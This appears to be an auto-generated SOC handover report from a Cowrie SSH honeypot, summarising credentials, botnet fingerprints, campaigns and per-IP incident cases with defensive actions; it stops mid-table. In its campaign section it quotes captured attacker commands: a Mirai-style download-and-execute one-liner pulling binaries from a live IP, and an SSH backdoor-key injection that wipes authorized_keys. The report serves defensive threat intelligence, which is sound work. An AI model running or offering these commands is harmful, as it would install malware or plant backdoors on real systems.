# 🛡 THIR · SOC Shift Handover Report

| Field | Value |
|---|---|
| **Report Date** | 2026-12-28 |
| **Generated At** | 2026-12-28T21:49:35Z |
| **Shift Time** | 21:49 UTC |
| **Honeypot Status** | ✅ HEALTHY |
| **Source** | Cowrie SSH Honeypot · Oracle Cloud HA · Port 2222 |

---

## 📊 Executive Summary

| Metric | Value |
|---|---|
| Total Sessions Captured | **527** |
| Confirmed Threats | **477** |
| False Positives Filtered | **50** (9.5%) |
| Unique Attacker IPs | **367** |
| Countries of Origin | **50** |
| High Severity Cases | **351** |
| Medium Severity Cases | **0** |
| Low Severity Cases | **176** |
| Malware Samples Analyzed | **9** HIGH · **26** MED · 0 empty upload attempt(s) |

---

## 🔑 Credential Intelligence

| Metric | Value |
|---|---|
| Total Auth Attempts | **1077** |
| Unique Credential Pairs | **932** |
| Unique Usernames | **262** |
| Unique Passwords | **797** |
| Successful Auth Pairs | **990** |

**Top Usernames:**

| Username | Attempts |
|---|---|
| `root` | 359 |
| `admin` | 94 |
| `ubuntu` | 24 |
| `test` | 20 |
| `user` | 17 |

**Top Passwords:**

| Password | Attempts |
|---|---|
| `123456` | 30 |
| `vivo12345` | 26 |
| `123` | 24 |
| `admin` | 21 |
| `Admin@1234` | 18 |

**Top Credential Pairs:**

| Username | Password | Attempts |
|---|---|---|
| `admin` | `vivo12345` | 26 |
| `admin` | `Admin@1234` | 18 |
| `test` | `test` | 17 |
| `admin` | `admin` | 13 |
| `root` | `admin` | 8 |

**⚠️ Successful Auth Pairs (Priority — cross-reference with IR cases):**

| Username | Password | Source IP | Timestamp |
|---|---|---|---|
| `admin` | `vivo12345` | `77.90.185.29` | 2026-12-28T02:55:53 |
| `ubuntu` | `ubuntu` | `193.47.62.147` | 2026-12-28T02:56:02 |
| `root` | `Dg123456` | `47.245.128.117` | 2026-12-28T02:56:07 |
| `root` | `HHZMSNEfa5gW` | `47.245.128.117` | 2026-12-28T02:56:07 |
| `admin` | `admin` | `138.226.239.234` | 2026-12-28T02:56:10 |
| `admin` | `Admin@1234` | `138.226.239.233` | 2026-12-28T02:57:01 |
| `test` | `test` | `138.226.239.233` | 2026-12-28T02:57:25 |
| `telecomadmin` | `admintelecom` | `185.252.112.239` | 2026-12-28T02:58:14 |
| `lab` | `lab` | `193.47.62.147` | 2026-12-28T02:58:20 |
| `ec2-user` | `12345` | `10.0.0.73` | 2026-12-28T03:00:11 |
| `ec2-user` | `b78FT7M0Ubgq` | `10.0.0.73` | 2026-12-28T03:00:12 |
| `gg` | `gg` | `193.47.62.147` | 2026-12-28T03:00:33 |
| `root` | `blueberry` | `10.0.0.73` | 2026-12-28T03:00:59 |
| `root` | `upJku2N09oxD` | `10.0.0.73` | 2026-12-28T03:01:00 |
| `root` | `tencent@2026` | `10.0.0.73` | 2026-12-28T03:01:21 |
| `root` | `pX75kaAiLt9U` | `10.0.0.73` | 2026-12-28T03:01:22 |
| `admin` | `Aa11111111` | `10.0.0.73` | 2026-12-28T03:01:34 |
| `admin` | `nglF5zz319Vp` | `10.0.0.73` | 2026-12-28T03:01:35 |
| `admin` | `Admin@1234` | `10.0.0.73` | 2026-12-28T03:02:02 |
| `ethereum` | `ethereum` | `193.47.62.147` | 2026-12-28T03:02:42 |
_… 970 more successful pair(s) in credentials.json_

---

## 🖥 SSH Fingerprint Intelligence

| Metric | Value |
|---|---|
| Total Sessions Parsed | **527** |
| Sessions with Fingerprint | **31** |
| Unique HASSH Fingerprints | **31** |

**Client Family Distribution:**

| Client Family | Sessions |
|---|---|
| OpenSSH | 220 |
| Go SSH scanner | 123 |
| libssh | 14 |
| Unknown | 6 |
| Nmap scanner | 2 |

**⚠️ Botnet/Scanner KEX Signatures Detected:**

| HASSH | Signature | Sessions | IPs |
|---|---|---|---|
| `f02b0c462905...` | libssh-based | 196 | 191 |
| `2ec37a7cc8da...` | Mirai/variant | 73 | 5 |
| `7d01d047ace6...` | Mirai/variant | 25 | 3 |
| `16443846184e...` | Generic scanner | 10 | 5 |
| `f555226df196...` | Mirai/variant | 7 | 3 |

**Top Fingerprints:**

| HASSH | Client | Sessions | IPs | Botnet Sig |
|---|---|---|---|---|
| `f02b0c462905...` | OpenSSH | 196 | 191 | libssh-based |
| `2ec37a7cc8da...` | Go SSH scanner | 73 | 5 | Mirai/variant |
| `7d01d047ace6...` | Go SSH scanner | 25 | 3 | Mirai/variant |
| `95420f9d932d...` | OpenSSH | 11 | 10 | — |
| `16443846184e...` | Go SSH scanner | 10 | 5 | Generic scanner |
| `f555226df196...` | libssh | 7 | 3 | Mirai/variant |
| `e54ef3ec27fe...` | Go SSH scanner | 4 | 4 | Generic scanner |
| `aae6b9604f6f...` | OpenSSH | 4 | 2 | libssh-based |

---

## ⚔️ Attack Campaign Intelligence

| Metric | Value |
|---|---|
| Total Command Clusters | **92** |
| Campaign Clusters | **3** |
| Highest Severity | **HIGH** |

**Active Campaigns:**

| Campaign | Severity | Sessions | IPs | TTPs |
|---|---|---|---|---|
| **Mirai/IoT Botnet** | 🔴 HIGH | 2 | 1 | `T1105, T1059.004, T1082, T1140` |
| **Mirai/IoT Botnet** | 🔴 HIGH | 6 | 2 | `T1082, T1105, T1059.004` |
| **mdrfckr SSH Key Injection** | 🔴 HIGH | 4 | 3 | `T1021.004, T1078, T1070, T1140` |

**🔴 HIGH · Mirai/IoT Botnet**

> Mirai-family IoT botnet. Executes busybox payloads for DDoS bot recruitment.

Representative commands:
```
admin
```
```
A=$(uname -m); case "$A" in x86_64|amd64) A=x64;; i?86) A=x86;; aarch64) A=arm64;; armv5*) A=arm5;; arm*) A=arm;; mips64*) A=mips64el;; *mipsel*|*mips*el) A=mipsel;; mips*) A=mips;; *) A=x64;; esac; U=/tmp/.ep; (wget -qO $U 'http://2.26.252.218/bins/execprobe_'${A}_legacy || busybox wget -qO $U 'http://2.26.252.218/bins/execprobe_'${A}_legacy) && chmod 700 $U && $U; rm -f $U; echo PDONE""1
```
```
uname -m
```
```
wget -qO $U http://2.26.252.218/bins/execprobe_${A}_legacy
```
```
busybox wget -qO $U http://2.26.252.218/bins/execprobe_${A}_legacy
```
Source IPs: `2.26.252.218`

**🔴 HIGH · Mirai/IoT Botnet**

> Mirai-family IoT botnet. Executes busybox payloads for DDoS bot recruitment.

Representative commands:
```
echo SHELL_TEST
```
```
/bin/busybox TEST
```
```
cat /proc
```
```
./
```
Source IPs: `92.118.39.10`, `92.118.39.14`

**🔴 HIGH · mdrfckr SSH Key Injection**

> Backdoor SSH key injection campaign. Wipes existing authorized_keys and injects attacker public key.

Representative commands:
```
cd ~; chattr -ia .ssh; lockr -ia .ssh
```
```
cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~
```
Source IPs: `106.75.77.231`, `47.242.241.54`, `182.40.195.233`

---

## 🌐 ASN Cluster Intelligence

| Metric | Value |
|---|---|
| Total IPs Analysed | **367** |
| Unique ASNs | **117** |
| High-Risk ASNs | **91** |
| Anon Infrastructure ASNs | **0** |

**Top Attack ASNs:**

| ASN | Provider | IPs | Risk |
|---|---|---|---|
| `AS0` |  | 83 | HIGH |
| `AS45102` | Alibaba (US) Technology Co., Ltd. | 61 | HIGH |
| `AS14061` | DigitalOcean, LLC | 19 | HIGH |
| `AS398324` | Censys, Inc. | 17 | HIGH |
| `AS45090` | Shenzhen Tencent Computer Systems Company Limited | 10 | HIGH |
| `AS37963` | Hangzhou Alibaba Advertising Co.,Ltd. | 10 | HIGH |
| `AS396982` | Google LLC | 8 | LOW |
| `AS8075` | Microsoft Corporation | 6 | HIGH |

---

---

## 🚨 Priority Cases — Immediate Attention (342)

> Cases with auth success, command execution, or file downloads.
> Each requires individual review. Never grouped.

### 🔴 HIGH · IR-020c5f9f5234

| Field | Detail |
|---|---|
| **Source IP** | `77.90.185[.]29` |
| **First Seen** | 2026-12-28 02:55 |
| **Last Seen** | 2026-12-28 02:55 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-28 02:55:52` | `cowrie.session.connect` |
| `2026-12-28 02:55:52` | `cowrie.client.version` |
| `2026-12-28 02:55:52` | `cowrie.client.kex` |
| `2026-12-28 02:55:53` | `cowrie.login.success` |
| `2026-12-28 02:55:53` | `cowrie.direct-tcpip.request` |
| `2026-12-28 02:55:53` | `cowrie.direct-tcpip.ja4` |
| `2026-12-28 02:55:53` | `cowrie.direct-tcpip.data` |
| `2026-12-28 02:55:53` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `77.90.185[.]29` to AbuseIPDB if not already reported
- [ ] Block `77.90.185[.]29` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-f7ed9b5860d6

| Field | Detail |
|---|---|
| **Source IP** | `193.47.62[.]147` |
| **First Seen** | 2026-12-28 02:56 |
| **Last Seen** | 2026-12-28 02:56 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `/bin/./uname -s -v -n -r -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-28 02:56:01` | `cowrie.session.connect` |
| `2026-12-28 02:56:01` | `cowrie.client.version` |
| `2026-12-28 02:56:01` | `cowrie.client.kex` |
| `2026-12-28 02:56:02` | `cowrie.login.success` |
| `2026-12-28 02:56:03` | `cowrie.session.params` |
| `2026-12-28 02:56:03` | `cowrie.command.input` |
| `2026-12-28 02:56:03` | `cowrie.log.closed` |
| `2026-12-28 02:56:03` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `193.47.62[.]147` to AbuseIPDB if not already reported
- [ ] Block `193.47.62[.]147` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-6390fd68d3e1

| Field | Detail |
|---|---|
| **Source IP** | `47.245.128[.]117` |
| **First Seen** | 2026-12-28 02:56 |
| **Last Seen** | 2026-12-28 02:56 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-28 02:56:06` | `cowrie.session.connect` |
| `2026-12-28 02:56:06` | `cowrie.client.version` |
| `2026-12-28 02:56:06` | `cowrie.client.kex` |
| `2026-12-28 02:56:07` | `cowrie.login.success` |
| `2026-12-28 02:56:07` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `47.245.128[.]117` to AbuseIPDB if not already reported
- [ ] Block `47.245.128[.]117` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-52022934c058

| Field | Detail |
|---|---|
| **Source IP** | `138.226.239[.]234` |
| **First Seen** | 2026-12-28 02:56 |
| **Last Seen** | 2026-12-28 02:56 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-28 02:56:09` | `cowrie.session.connect` |
| `2026-12-28 02:56:09` | `cowrie.client.version` |
| `2026-12-28 02:56:09` | `cowrie.client.kex` |
| `2026-12-28 02:56:10` | `cowrie.login.success` |
| `2026-12-28 02:56:10` | `cowrie.direct-tcpip.request` |
| `2026-12-28 02:56:10` | `cowrie.direct-tcpip.ja4` |
| `2026-12-28 02:56:10` | `cowrie.direct-tcpip.data` |
| `2026-12-28 02:56:10` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `138.226.239[.]234` to AbuseIPDB if not already reported
- [ ] Block `138.226.239[.]234` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-bc0be36f8429

| Field | Detail |
|---|---|
| **Source IP** | `138.226.239[.]233` |
| **First Seen** | 2026-12-28 02:57 |
| **Last Seen** | 2026-12-28 02:57 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-28 02:57:01` | `cowrie.session.connect` |
| `2026-12-28 02:57:01` | `cowrie.client.version` |
| `2026-12-28 02:57:01` | `cowrie.client.kex` |
| `2026-12-28 02:57:01` | `cowrie.login.success` |
| `2026-12-28 02:57:02` | `cowrie.direct-tcpip.request` |
| `2026-12-28 02:57:02` | `cowrie.direct-tcpip.ja4` |
| `2026-12-28 02:57:02` | `cowrie.direct-tcpip.data` |
| `2026-12-28 02:57:02` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `138.226.239[.]233` to AbuseIPDB if not already reported
- [ ] Block `138.226.239[.]233` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-8f1711de36fd

| Field | Detail |
|---|---|
| **Source IP** | `104.28.214[.]53` |
| **First Seen** | 2026-12-28 03:06 |
| **Last Seen** | 2026-12-28 03:07 |
| **Session Duration** | 18s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-28 03:06:56` | `cowrie.session.connect` |
| `2026-12-28 03:06:56` | `cowrie.client.version` |
| `2026-12-28 03:06:57` | `cowrie.client.kex` |
| `2026-12-28 03:07:00` | `cowrie.login.success` |
| `2026-12-28 03:07:02` | `cowrie.direct-tcpip.request` |
| `2026-12-28 03:07:03` | `cowrie.direct-tcpip.ja4` |
| `2026-12-28 03:07:03` | `cowrie.direct-tcpip.data` |
| `2026-12-28 03:07:04` | `cowrie.direct-tcpip.request` |
| `2026-12-28 03:07:05` | `cowrie.direct-tcpip.ja4` |
| `2026-12-28 03:07:05` | `cowrie.direct-tcpip.data` |
| `2026-12-28 03:07:06` | `cowrie.direct-tcpip.request` |
| `2026-12-28 03:07:07` | `cowrie.direct-tcpip.ja4` |
| `2026-12-28 03:07:07` | `cowrie.direct-tcpip.data` |
| `2026-12-28 03:07:08` | `cowrie.direct-tcpip.request` |
| `2026-12-28 03:07:09` | `cowrie.direct-tcpip.ja4` |
| … | _8 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `104.28.214[.]53` to AbuseIPDB if not already reported
- [ ] Block `104.28.214[.]53` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-88300de22b86

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]71` |
| **First Seen** | 2026-12-28 03:08 |
| **Last Seen** | 2026-12-28 03:08 |
| **Session Duration** | 8s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_88c28db0d73bedabdd17aca4404489f2_small_control'"'"' '"'"'check_88c28db0d73bedabdd17aca4404489f2'"'"'', printf '\n%s|%s\n' 'check_88c28db0d73bedabdd17aca4404489f2_small_control' 'check_88c28db0d73bedabdd17aca4404489f2', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_88c28db0d73bedabdd17aca4404489f2_small_math'"'"' "$((116*597+91))"', (116*597+91, printf '\n%s|%s\n' 'check_88c28db0d73bedabdd17aca4404489f2_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-28 03:08:38` | `cowrie.session.connect` |
| `2026-12-28 03:08:38` | `cowrie.client.version` |
| `2026-12-28 03:08:38` | `cowrie.client.kex` |
| `2026-12-28 03:08:41` | `cowrie.login.success` |
| `2026-12-28 03:08:42` | `cowrie.client.size` |
| `2026-12-28 03:08:43` | `cowrie.session.params` |
| `2026-12-28 03:08:44` | `cowrie.command.input` |
| `2026-12-28 03:08:44` | `cowrie.command.input` |
| `2026-12-28 03:08:44` | `cowrie.command.input` |
| `2026-12-28 03:08:44` | `cowrie.command.input` |
| `2026-12-28 03:08:44` | `cowrie.command.input` |
| `2026-12-28 03:08:44` | `cowrie.command.input` |
| `2026-12-28 03:08:44` | `cowrie.command.input` |
| `2026-12-28 03:08:44` | `cowrie.command.input` |
| `2026-12-28 03:08:44` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]71` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]71` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-1d76c88f3213

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]71` |
| **First Seen** | 2026-12-28 03:10 |
| **Last Seen** | 2026-12-28 03:10 |
| **Session Duration** | 9s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_31177f3d69e11db773e67d6f45a631fd_small_control'"'"' '"'"'check_31177f3d69e11db773e67d6f45a631fd'"'"'', printf '\n%s|%s\n' 'check_31177f3d69e11db773e67d6f45a631fd_small_control' 'check_31177f3d69e11db773e67d6f45a631fd', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_31177f3d69e11db773e67d6f45a631fd_small_math'"'"' "$((604*862+55))"', (604*862+55, printf '\n%s|%s\n' 'check_31177f3d69e11db773e67d6f45a631fd_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-28 03:10:23` | `cowrie.session.connect` |
| `2026-12-28 03:10:23` | `cowrie.client.version` |
| `2026-12-28 03:10:23` | `cowrie.client.kex` |
| `2026-12-28 03:10:26` | `cowrie.login.success` |
| `2026-12-28 03:10:28` | `cowrie.client.size` |
| `2026-12-28 03:10:29` | `cowrie.session.params` |
| `2026-12-28 03:10:30` | `cowrie.command.input` |
| `2026-12-28 03:10:30` | `cowrie.command.input` |
| `2026-12-28 03:10:30` | `cowrie.command.input` |
| `2026-12-28 03:10:30` | `cowrie.command.input` |
| `2026-12-28 03:10:30` | `cowrie.command.input` |
| `2026-12-28 03:10:30` | `cowrie.command.input` |
| `2026-12-28 03:10:30` | `cowrie.command.input` |
| `2026-12-28 03:10:30` | `cowrie.command.input` |
| `2026-12-28 03:10:30` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]71` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]71` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-198242c469df

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]71` |
| **First Seen** | 2026-12-28 03:11 |
| **Last Seen** | 2026-12-28 03:12 |
| **Session Duration** | 8s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_33c45ecddc6800e68e3f6700f7d3f7c9_small_control'"'"' '"'"'check_33c45ecddc6800e68e3f6700f7d3f7c9'"'"'', printf '\n%s|%s\n' 'check_33c45ecddc6800e68e3f6700f7d3f7c9_small_control' 'check_33c45ecddc6800e68e3f6700f7d3f7c9', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_33c45ecddc6800e68e3f6700f7d3f7c9_small_math'"'"' "$((292*486+61))"', (292*486+61, printf '\n%s|%s\n' 'check_33c45ecddc6800e68e3f6700f7d3f7c9_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-28 03:11:54` | `cowrie.session.connect` |
| `2026-12-28 03:11:54` | `cowrie.client.version` |
| `2026-12-28 03:11:54` | `cowrie.client.kex` |
| `2026-12-28 03:11:56` | `cowrie.login.success` |
| `2026-12-28 03:11:58` | `cowrie.client.size` |
| `2026-12-28 03:11:59` | `cowrie.session.params` |
| `2026-12-28 03:11:59` | `cowrie.command.input` |
| `2026-12-28 03:11:59` | `cowrie.command.input` |
| `2026-12-28 03:11:59` | `cowrie.command.input` |
| `2026-12-28 03:11:59` | `cowrie.command.input` |
| `2026-12-28 03:11:59` | `cowrie.command.input` |
| `2026-12-28 03:11:59` | `cowrie.command.input` |
| `2026-12-28 03:11:59` | `cowrie.command.input` |
| `2026-12-28 03:11:59` | `cowrie.command.input` |
| `2026-12-28 03:11:59` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]71` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]71` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e5c77ad45f04

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]71` |
| **First Seen** | 2026-12-28 03:13 |
| **Last Seen** | 2026-12-28 03:13 |
| **Session Duration** | 8s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_db9a3f84265687a803544f8d1433ced5_small_control'"'"' '"'"'check_db9a3f84265687a803544f8d1433ced5'"'"'', printf '\n%s|%s\n' 'check_db9a3f84265687a803544f8d1433ced5_small_control' 'check_db9a3f84265687a803544f8d1433ced5', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_db9a3f84265687a803544f8d1433ced5_small_math'"'"' "$((387*405+56))"', (387*405+56, printf '\n%s|%s\n' 'check_db9a3f84265687a803544f8d1433ced5_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-28 03:13:25` | `cowrie.session.connect` |
| `2026-12-28 03:13:26` | `cowrie.client.version` |
| `2026-12-28 03:13:26` | `cowrie.client.kex` |
| `2026-12-28 03:13:28` | `cowrie.login.success` |
| `2026-12-28 03:13:30` | `cowrie.client.size` |
| `2026-12-28 03:13:31` | `cowrie.session.params` |
| `2026-12-28 03:13:32` | `cowrie.command.input` |
| `2026-12-28 03:13:32` | `cowrie.command.input` |
| `2026-12-28 03:13:32` | `cowrie.command.input` |
| `2026-12-28 03:13:32` | `cowrie.command.input` |
| `2026-12-28 03:13:32` | `cowrie.command.input` |
| `2026-12-28 03:13:32` | `cowrie.command.input` |
| `2026-12-28 03:13:32` | `cowrie.command.input` |
| `2026-12-28 03:13:32` | `cowrie.command.input` |
| `2026-12-28 03:13:32` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]71` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]71` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-64da58ff130b

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]71` |
| **First Seen** | 2026-12-28 03:14 |
| **Last Seen** | 2026-12-28 03:15 |
| **Session Duration** | 9s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_e2f06ade830b2ff120a3189cf15ffe33_small_control'"'"' '"'"'check_e2f06ade830b2ff120a3189cf15ffe33'"'"'', printf '\n%s|%s\n' 'check_e2f06ade830b2ff120a3189cf15ffe33_small_control' 'check_e2f06ade830b2ff120a3189cf15ffe33', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_e2f06ade830b2ff120a3189cf15ffe33_small_math'"'"' "$((271*602+91))"', (271*602+91, printf '\n%s|%s\n' 'check_e2f06ade830b2ff120a3189cf15ffe33_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-28 03:14:52` | `cowrie.session.connect` |
| `2026-12-28 03:14:52` | `cowrie.client.version` |
| `2026-12-28 03:14:52` | `cowrie.client.kex` |
| `2026-12-28 03:14:55` | `cowrie.login.success` |
| `2026-12-28 03:14:57` | `cowrie.client.size` |
| `2026-12-28 03:14:57` | `cowrie.session.params` |
| `2026-12-28 03:14:58` | `cowrie.command.input` |
| `2026-12-28 03:14:58` | `cowrie.command.input` |
| `2026-12-28 03:14:58` | `cowrie.command.input` |
| `2026-12-28 03:14:58` | `cowrie.command.input` |
| `2026-12-28 03:14:58` | `cowrie.command.input` |
| `2026-12-28 03:14:58` | `cowrie.command.input` |
| `2026-12-28 03:14:58` | `cowrie.command.input` |
| `2026-12-28 03:14:58` | `cowrie.command.input` |
| `2026-12-28 03:14:58` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]71` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]71` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-da858646ec70

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]71` |
| **First Seen** | 2026-12-28 03:16 |
| **Last Seen** | 2026-12-28 03:16 |
| **Session Duration** | 9s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_7bcb07281b9149aca2bc9da1d9fa5e0b_small_control'"'"' '"'"'check_7bcb07281b9149aca2bc9da1d9fa5e0b'"'"'', printf '\n%s|%s\n' 'check_7bcb07281b9149aca2bc9da1d9fa5e0b_small_control' 'check_7bcb07281b9149aca2bc9da1d9fa5e0b', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_7bcb07281b9149aca2bc9da1d9fa5e0b_small_math'"'"' "$((785*842+70))"', (785*842+70, printf '\n%s|%s\n' 'check_7bcb07281b9149aca2bc9da1d9fa5e0b_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-28 03:16:21` | `cowrie.session.connect` |
| `2026-12-28 03:16:21` | `cowrie.client.version` |
| `2026-12-28 03:16:21` | `cowrie.client.kex` |
| `2026-12-28 03:16:24` | `cowrie.login.success` |
| `2026-12-28 03:16:26` | `cowrie.client.size` |
| `2026-12-28 03:16:27` | `cowrie.session.params` |
| `2026-12-28 03:16:27` | `cowrie.command.input` |
| `2026-12-28 03:16:27` | `cowrie.command.input` |
| `2026-12-28 03:16:27` | `cowrie.command.input` |
| `2026-12-28 03:16:27` | `cowrie.command.input` |
| `2026-12-28 03:16:27` | `cowrie.command.input` |
| `2026-12-28 03:16:27` | `cowrie.command.input` |
| `2026-12-28 03:16:27` | `cowrie.command.input` |
| `2026-12-28 03:16:27` | `cowrie.command.input` |
| `2026-12-28 03:16:27` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]71` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]71` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-9900fd8cf123

| Field | Detail |
|---|---|
| **Source IP** | `47.79.237[.]128` |
| **First Seen** | 2026-12-28 03:18 |
| **Last Seen** | 2026-12-28 03:18 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
